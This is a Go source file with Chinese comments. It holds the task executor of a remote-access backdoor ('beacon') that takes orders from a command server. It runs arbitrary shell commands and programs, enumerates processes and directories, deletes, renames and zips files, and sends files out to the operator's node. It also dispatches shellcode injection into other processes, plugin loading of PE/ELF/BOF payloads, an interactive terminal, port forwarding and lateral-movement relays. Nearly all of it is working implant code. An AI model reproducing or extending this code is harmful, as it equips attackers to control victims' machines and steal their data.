package main

import (
	"archive/zip"
	"context"
	"encoding/base64"
	"encoding/csv"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"log"
	"os"
	"os/exec"
	"path/filepath"
	"runtime"
	"strings"
	"time"
	"unicode/utf8"

	"xuantong/tcpproto"
)

// 任务执行的护栏。
const (
	// maxOutputBytes 是单条任务输出的上限（与内置后门的 512 KiB 口径一致）。
	maxOutputBytes = 512 << 10
	// shellTimeout 是单条命令/程序的执行上限：超时即回报失败，不挂住心跳。
	shellTimeout = 120 * time.Second
	// procMaxEntries / procMaxBytes 是进程快照的上限（与 beaconsdk 一致）。
	procMaxEntries = 2048
	procMaxBytes   = 512 << 10
	// dirMaxEntries / dirMaxBytes 是目录清单的上限。清单走带外通道进结果帧，
	// 单帧上限 1 MiB：不封顶的话大目录会让结果帧超限、结果发不出去。
	dirMaxEntries = 4096
	dirMaxBytes   = 256 << 10
)

// execute 执行一条任务并返回结果信封。**任何情况下都不 panic 外泄**：
// 单条任务崩溃只回执一条失败结果，不得带走进程。
func (b *beacon) execute(task tcpproto.Task) (res tcpproto.Result) {
	res = tcpproto.Result{
		TaskID: task.ID,
		Token:  task.Token,
		Status: tcpproto.StatusOK,
		Sleep:  uint16(b.sleepSeconds()),
	}
	defer func() {
		if p := recover(); p != nil {
			log.Printf("任务 %s（%s）执行 panic：%v", task.ID, task.Type, p)
			res = tcpproto.Result{
				TaskID: task.ID, Token: task.Token, Status: tcpproto.StatusError,
				Output: []byte(fmt.Sprintf("任务执行崩溃：%v", p)),
				Sleep:  uint16(b.sleepSeconds()),
			}
		}
	}()

	content := string(task.Content)
	switch tcpproto.NormalizeType(task.Type) {
	case tcpproto.TaskExit:
		res.Output = []byte("已受理下线任务")
		return res

	case tcpproto.TaskSetSleep:
		secs, err := tcpproto.SleepSeconds(content)
		if err != nil {
			return failed(res, err)
		}
		b.setSleep(secs)
		res.Sleep = uint16(secs)
		res.Output = []byte(fmt.Sprintf("心跳间隔已调整为 %d 秒", secs))
		return res

	case tcpproto.TaskCommand:
		if strings.TrimSpace(content) == "" {
			return failed(res, fmt.Errorf("0xA1 命令内容为空"))
		}
		out, err := runShell(content)
		res.Output = []byte(out)
		if err != nil {
			res.Status = tcpproto.StatusError
		}
		return res

	case tcpproto.TaskProcessList:
		snapshot, count, err := procListSnapshot()
		if err != nil {
			return failed(res, err)
		}
		if res.Extras == nil {
			res.Extras = map[string][]byte{}
		}
		res.Extras[tcpproto.ExtraProcess] = snapshot
		// 文案与 spec/beacon-development.md §3.2 一致；条数在快照 JSON 里。
		_ = count
		res.Output = []byte("进程获取成功！")
		return res

	case tcpproto.TaskDirList:
		path, err := tcpproto.TaskPath(content)
		if err != nil {
			return failed(res, err)
		}
		listing, err := listDir(path)
		if err != nil {
			return failed(res, err)
		}
		encoded, err := tcpproto.EncodeDir(listing)
		if err != nil {
			return failed(res, err)
		}
		if res.Extras == nil {
			res.Extras = map[string][]byte{}
		}
		res.Extras[tcpproto.ExtraDir] = encoded
		// 结果文案对齐内置后门与平台口径：目录清单本身经 0xA4 带外通道进缓存
		// （master 的目录页读 GetFileDir），任务结果只回一句可读的成功提示。
		res.Output = []byte("读取成功！")
		return res

	case tcpproto.TaskFileUpload:
		// 0xA5 投递文件：从文件节点拉取对象并落到目标目录（见 deliver.go）。
		return b.executeDeliver(task)

	case tcpproto.TaskFileDownload:
		// 0xA6 回传文件：把本机文件推送到文件节点（见 deliver.go）。
		return b.executeExfil(task)

	case tcpproto.TaskFileDelete:
		path, err := tcpproto.TaskPath(content)
		if err != nil {
			return failed(res, err)
		}
		if err := os.Remove(path); err != nil {
			return failed(res, fmt.Errorf("删除 %s 失败：%w", path, err))
		}
		res.Output = []byte("已删除：" + path)
		return res

	case tcpproto.TaskCompress:
		c, err := tcpproto.ParseCompress(content)
		if err != nil {
			return failed(res, err)
		}
		if err := compressPath(c.Path, c.NewName); err != nil {
			return failed(res, err)
		}
		res.Output = []byte("已压缩：" + c.Path + " → " + c.NewName)
		return res

	case tcpproto.TaskRename:
		r, err := tcpproto.ParseRename(content)
		if err != nil {
			return failed(res, err)
		}
		if err := os.Rename(r.Path, r.NewPath); err != nil {
			return failed(res, fmt.Errorf("重命名失败：%w", err))
		}
		res.Output = []byte("已重命名：" + r.Path + " → " + r.NewPath)
		return res

	case tcpproto.TaskMkdir:
		path, err := tcpproto.TaskPath(content)
		if err != nil {
			return failed(res, err)
		}
		if err := os.MkdirAll(path, 0o755); err != nil {
			return failed(res, fmt.Errorf("创建目录失败：%w", err))
		}
		res.Output = []byte("已创建目录：" + path)
		return res

	case tcpproto.TaskPluginLoad:
		// 0xA8：解析五段 → 取件（WS + 凭据握手）→ 按类型执行（bof/pe/elf/其它）。
		return b.executePlugin(task)

	case tcpproto.TaskPluginControl:
		// 0xAB：插件治理（list / kill|<编号>），见 pluginctl.go。
		return b.executePluginControl(task)

	case tcpproto.TaskExecFile:
		e, err := tcpproto.ParseExecFile(content)
		if err != nil {
			return failed(res, err)
		}
		out, err := runProgram(e.Path, e.Args)
		res.Output = []byte(out)
		if err != nil {
			res.Status = tcpproto.StatusError
		}
		return res

	case tcpproto.TaskTerminal:
		// 0xB3 超级终端：按任务内容直连 pty_worker 的终端 WebSocket，
		// 字节流不经过监听器与 master（见 terminal.go）。
		return b.executeTerminal(task)

	case tcpproto.TaskProcessKill:
		// 0xAA 终止进程：内容为十进制 PID（见 procops*.go）。
		return b.executeProcessKill(task)

	case tcpproto.TaskProcessClone:
		// 0xA3 进程克隆：五段内容，拉取一次性 shellcode 后克隆模板进程并注入。
		return b.executeProcessClone(task)

	case tcpproto.TaskProcessInject:
		// 0xB4 分段注入：五段内容，拉取一次性 shellcode 后注入目标 PID。
		return b.executeProcessInject(task)

	case tcpproto.TaskPortForward:
		// 0xB5 端口转发：长驻任务，受理即回执，隧道在后台维持（见 forward.go）。
		return b.executeForward(task)

	case tcpproto.TaskRelayLink:
		return b.executeRelayLink(task, res)

	case tcpproto.TaskRelayUnlink:
		return b.executeRelayUnlink(task, res)

	default:
		// 未知类型如实回报「不支持该功能」并继续运行：静默丢弃等于让任务永久 pending。
		res.Status = tcpproto.StatusUnsupported
		res.Output = []byte(tcpproto.UnsupportedNotice)
		return res
	}
}

// executeRelayLink 处理 0xB6：连上监听器节点的中继端点，与叶子传输对接。
//
// 父级是**笨管道**：中继通道与叶子传输之间只做字节 copy，不解析 xt-lateral
// 帧、不持有 link_key。任务结果只回报「已启动 / 失败原因」，不回显 relay_key
// 与父级地址。
func (b *beacon) executeRelayLink(task tcpproto.Task, res tcpproto.Result) tcpproto.Result {
	if b.cfg.Lateral.Role != lateralRoleParent {
		// 直连后门收到横向任务：如实回报不支持并继续心跳，不得崩溃。
		res.Status = tcpproto.StatusUnsupported
		res.Output = []byte("不支持该功能：当前后门未配置横向链路")
		return res
	}
	relay, err := tcpproto.ParseRelay(string(task.Content))
	if err != nil {
		return failed(res, err)
	}
	if relay.IsStream() {
		return failed(res, errors.New("不支持该功能：多级中继（stream 形态）未实现"))
	}
	msg, err := b.relays.start(relay, b.host.BeaconID)
	if err != nil {
		return failed(res, err)
	}
	res.Output = []byte(msg)
	return res
}

// executeRelayUnlink 处理 0xB7：停止对应 link_id 的中继。
//
// 幂等：重复下发都成功（本机没有该中继也算成功）。
func (b *beacon) executeRelayUnlink(task tcpproto.Task, res tcpproto.Result) tcpproto.Result {
	if b.cfg.Lateral.Role != lateralRoleParent {
		res.Status = tcpproto.StatusUnsupported
		res.Output = []byte("不支持该功能：当前后门未配置横向链路")
		return res
	}
	linkID, err := tcpproto.ParseRelayClose(string(task.Content))
	if err != nil {
		return failed(res, err)
	}
	if b.relays.stop(linkID) {
		res.Output = []byte(fmt.Sprintf("链路中继已停止（link_id=%s）", linkID))
		return res
	}
	res.Output = []byte(fmt.Sprintf("链路中继已停止（link_id=%s，本机无该中继）", linkID))
	return res
}

// failed 把错误包成失败结果。
func failed(res tcpproto.Result, err error) tcpproto.Result {
	res.Status = tcpproto.StatusError
	res.Output = []byte(err.Error())
	return res
}

// truncateOutput 按字节上限截断输出并加尾标。
func truncateOutput(s string) string {
	if len(s) <= maxOutputBytes {
		return s
	}
	return s[:maxOutputBytes] + "\n…（输出超长，已截断）"
}

// runShell 在目标系统 shell 里执行命令，回显 stdout/stderr 与退出码。
func runShell(command string) (string, error) {
	ctx, cancel := context.WithTimeout(context.Background(), shellTimeout)
	defer cancel()

	var cmd *exec.Cmd
	if runtime.GOOS == "windows" {
		cmd = exec.CommandContext(ctx, "cmd.exe", "/C", command)
	} else {
		cmd = exec.CommandContext(ctx, "/bin/sh", "-c", command)
	}
	out, err := cmd.CombinedOutput()
	text := truncateOutput(string(out))
	if ctx.Err() == context.DeadlineExceeded {
		return text + fmt.Sprintf("\n[执行超时：%s]", shellTimeout), fmt.Errorf("命令执行超时")
	}
	if err != nil {
		if exitErr, ok := err.(*exec.ExitError); ok {
			return text + fmt.Sprintf("\n[exit code: %d]", exitErr.ExitCode()), nil
		}
		return text + "\n[error: " + err.Error() + "]", err
	}
	return text + "\n[exit code: 0]", nil
}

// runProgram 直接执行一个程序（不经 shell），参数按空白切分。
func runProgram(path, rawArgs string) (string, error) {
	ctx, cancel := context.WithTimeout(context.Background(), shellTimeout)
	defer cancel()
	args := strings.Fields(rawArgs)
	cmd := exec.CommandContext(ctx, path, args...)
	out, err := cmd.CombinedOutput()
	text := truncateOutput(string(out))
	if ctx.Err() == context.DeadlineExceeded {
		return text + fmt.Sprintf("\n[执行超时：%s]", shellTimeout), fmt.Errorf("程序执行超时")
	}
	if err != nil {
		if exitErr, ok := err.(*exec.ExitError); ok {
			return text + fmt.Sprintf("\n[exit code: %d]", exitErr.ExitCode()), nil
		}
		return text + "\n[error: " + err.Error() + "]", err
	}
	return text + "\n[exit code: 0]", nil
}

// procListV2 是进程快照的 JSON 形状（字段名与 beaconsdk.ProcListV2 一致）。
type procListV2 struct {
	Version     int         `json:"version"`
	GeneratedAt int64       `json:"generated_at"`
	Total       int         `json:"total"`
	Truncated   bool        `json:"truncated,omitempty"`
	Error       string      `json:"error,omitempty"`
	Entries     []procEntry `json:"entries"`
}

// procEntry 是单条进程记录（字段名与 beaconsdk.ProcEntry 一致）。
type procEntry struct {
	PID     int32  `json:"pid"`
	PPID    int32  `json:"ppid"`
	Name    string `json:"name"`
	User    string `json:"user"`
	Arch    string `json:"arch"`
	Session int32  `json:"session"`
	Path    string `json:"path"`
}

// procListSnapshot 采集进程列表并序列化为 v2 JSON。
//
// 采集用系统自带工具（Linux 的 ps、Windows 的 tasklist），不引第三方库：
// beacon 必须能在 Win7 上用 go 1.20 纯标准库编译。
func procListSnapshot() ([]byte, int, error) {
	entries, err := collectProcesses()
	if err != nil {
		return nil, 0, err
	}
	snap := procListV2{Version: 2, GeneratedAt: time.Now().Unix(), Entries: []procEntry{}}
	total := len(entries)
	if total > procMaxEntries {
		entries = entries[:procMaxEntries]
		snap.Truncated = true
	}
	snap.Total = total
	snap.Entries = entries

	raw, err := json.Marshal(snap)
	if err != nil {
		return nil, 0, err
	}
	for len(raw) > procMaxBytes && len(snap.Entries) > 0 {
		// 超限时按比例裁剪条目（宁可少报，也不能超限）。
		snap.Entries = snap.Entries[:len(snap.Entries)*9/10]
		snap.Truncated = true
		if raw, err = json.Marshal(snap); err != nil {
			return nil, 0, err
		}
	}
	return raw, len(snap.Entries), nil
}

// collectProcesses 按平台采集进程列表。
func collectProcesses() ([]procEntry, error) {
	if runtime.GOOS == "windows" {
		return collectProcessesWindows()
	}
	return collectProcessesUnix()
}

// collectProcessesUnix 用 ps 采集（Linux / darwin）。
func collectProcessesUnix() ([]procEntry, error) {
	out, err := exec.Command("ps", "-eo", "pid=,ppid=,user=,comm=").Output()
	if err != nil {
		return nil, fmt.Errorf("读取进程列表失败：%w", err)
	}
	entries := make([]procEntry, 0, 128)
	trimmed := strings.Split(strings.TrimSpace(string(out)), "\n")
	for _, line := range trimmed {
		fields := strings.Fields(line)
		if len(fields) < 4 {
			continue
		}
		var pid, ppid int
		if _, err := fmt.Sscanf(fields[0], "%d", &pid); err != nil {
			continue
		}
		if _, err := fmt.Sscanf(fields[1], "%d", &ppid); err != nil {
			continue
		}
		entries = append(entries, procEntry{
			PID: int32(pid), PPID: int32(ppid),
			Name: fields[3], User: fields[2],
		})
	}
	return entries, nil
}

// collectProcessesWindows 采集进程列表：优先 wmic（能拿到 PPID 与映像路径），
// 失败时回落 tasklist（只有 PID / 名称 / 会话）。
//
// 两者都是 Win7 自带工具，输出为 ASCII 列名；中文路径等字段即使含 GBK 字节，
// 也只影响展示（监听器侧会做编码归一），不影响解析。
func collectProcessesWindows() ([]procEntry, error) {
	if entries, err := collectProcessesWmic(); err == nil && len(entries) > 0 {
		return entries, nil
	}
	out, err := exec.Command("tasklist", "/fo", "csv", "/nh").Output()
	if err != nil {
		return nil, fmt.Errorf("读取进程列表失败：%w", err)
	}
	reader := csv.NewReader(strings.NewReader(string(out)))
	reader.FieldsPerRecord = -1
	reader.LazyQuotes = true
	entries := make([]procEntry, 0, 256)
	for {
		record, err := reader.Read()
		if err == io.EOF {
			break
		}
		if err != nil {
			// 单行格式异常不放弃整张表。
			continue
		}
		if len(record) < 4 {
			continue
		}
		var pid int
		if _, err := fmt.Sscanf(strings.TrimSpace(record[1]), "%d", &pid); err != nil {
			continue
		}
		var session int
		_, _ = fmt.Sscanf(strings.TrimSpace(record[3]), "%d", &session)
		entries = append(entries, procEntry{
			PID: int32(pid), Name: record[0], Session: int32(session),
			Arch: runtime.GOARCH,
		})
	}
	return entries, nil
}

// collectProcessesWmic 用 wmic 采集带 PPID 与路径的进程列表。
func collectProcessesWmic() ([]procEntry, error) {
	out, err := exec.Command("wmic", "process", "get",
		"ProcessId,ParentProcessId,Name,ExecutablePath", "/format:csv").Output()
	if err != nil {
		return nil, err
	}
	text := strings.ReplaceAll(string(out), "\r\n", "\n")
	lines := strings.Split(text, "\n")
	entries := make([]procEntry, 0, 256)
	for _, line := range lines {
		line = strings.TrimSpace(line)
		if line == "" {
			continue
		}
		// CSV: Node,ExecutablePath,Name,ParentProcessId,ProcessId
		fields := strings.Split(line, ",")
		if len(fields) < 5 {
			continue
		}
		var pid, ppid int
		if _, err := fmt.Sscanf(strings.TrimSpace(fields[4]), "%d", &pid); err != nil || pid <= 0 {
			continue
		}
		_, _ = fmt.Sscanf(strings.TrimSpace(fields[3]), "%d", &ppid)
		name := strings.TrimSpace(fields[2])
		if name == "" {
			continue
		}
		entries = append(entries, procEntry{
			PID: int32(pid), PPID: int32(ppid), Name: name,
			Arch: runtime.GOARCH, Path: strings.TrimSpace(fields[1]),
		})
	}
	return entries, nil
}

// listDir 列举目录，返回 tcpproto.DirListing（条目为 [名称, 大小, 类型, 修改时间]）。
func listDir(path string) (tcpproto.DirListing, error) {
	items, err := os.ReadDir(path)
	if err != nil {
		return tcpproto.DirListing{}, fmt.Errorf("列举目录 %s 失败：%w", path, err)
	}
	// 条目数与字节数都要封顶：目录清单走带外通道进结果帧，单帧上限是
	// 1 MiB。不封顶的话，一个大目录（系统目录动辄上千项）会让结果帧超限，
	// 帧层直接报错——结果发不出去，任务永远停在「执行中」。
	truncated := false
	if len(items) > dirMaxEntries {
		items = items[:dirMaxEntries]
		truncated = true
	}
	entries := make([][]string, 0, len(items))
	size := 0
	for _, item := range items {
		info, err := item.Info()
		if err != nil {
			continue
		}
		kind := "file"
		if item.IsDir() {
			kind = "dir"
		} else if info.Mode()&os.ModeSymlink != 0 {
			kind = "link"
		}
		row := []string{
			encodeFileName(item.Name()),
			fmt.Sprintf("%d", info.Size()),
			kind,
			fmt.Sprintf("%d", info.ModTime().Unix()),
			info.Mode().String(),
		}
		size += len(row[0]) + len(row[1]) + len(row[2]) + len(row[3]) + len(row[4]) + 32
		if size > dirMaxBytes {
			truncated = true
			break
		}
		entries = append(entries, row)
	}
	listing := tcpproto.DirListing{Path: path, Entries: entries}
	if truncated {
		listing.Truncated = true
		log.Printf("目录 %s 的清单超出上限，已截断（%d 项）", path, len(entries))
	}
	return listing, nil
}

// encodeFileName 把非 UTF-8 文件名（中文 Windows 的 GBK 名字）转义成可放进 JSON
// 的形式：JSON 会把非法 UTF-8 换成 U+FFFD，原始字节就丢了。监听器侧会解码
// "b64:" 前缀并还原成本地可读文本。
func encodeFileName(name string) string {
	if utf8.ValidString(name) {
		return name
	}
	return "b64:" + base64.StdEncoding.EncodeToString([]byte(name))
}

// compressPath 把文件或目录压缩为 zip。
func compressPath(src, dst string) error {
	info, err := os.Stat(src)
	if err != nil {
		return fmt.Errorf("读取 %s 失败：%w", src, err)
	}
	out, err := os.Create(dst)
	if err != nil {
		return fmt.Errorf("创建 %s 失败：%w", dst, err)
	}
	defer out.Close()
	zw := zip.NewWriter(out)
	defer zw.Close()

	if !info.IsDir() {
		return addZipFile(zw, src, filepath.Base(src))
	}
	base := filepath.Base(src)
	return filepath.Walk(src, func(path string, fi os.FileInfo, err error) error {
		if err != nil {
			return err
		}
		if fi.IsDir() {
			return nil
		}
		rel, err := filepath.Rel(src, path)
		if err != nil {
			return err
		}
		return addZipFile(zw, path, filepath.Join(base, rel))
	})
}

// addZipFile 往 zip 里写一个文件。
func addZipFile(zw *zip.Writer, path, name string) error {
	f, err := os.Open(path)
	if err != nil {
		return err
	}
	defer f.Close()
	w, err := zw.Create(name)
	if err != nil {
		return err
	}
	_, err = io.Copy(w, f)
	return err
}
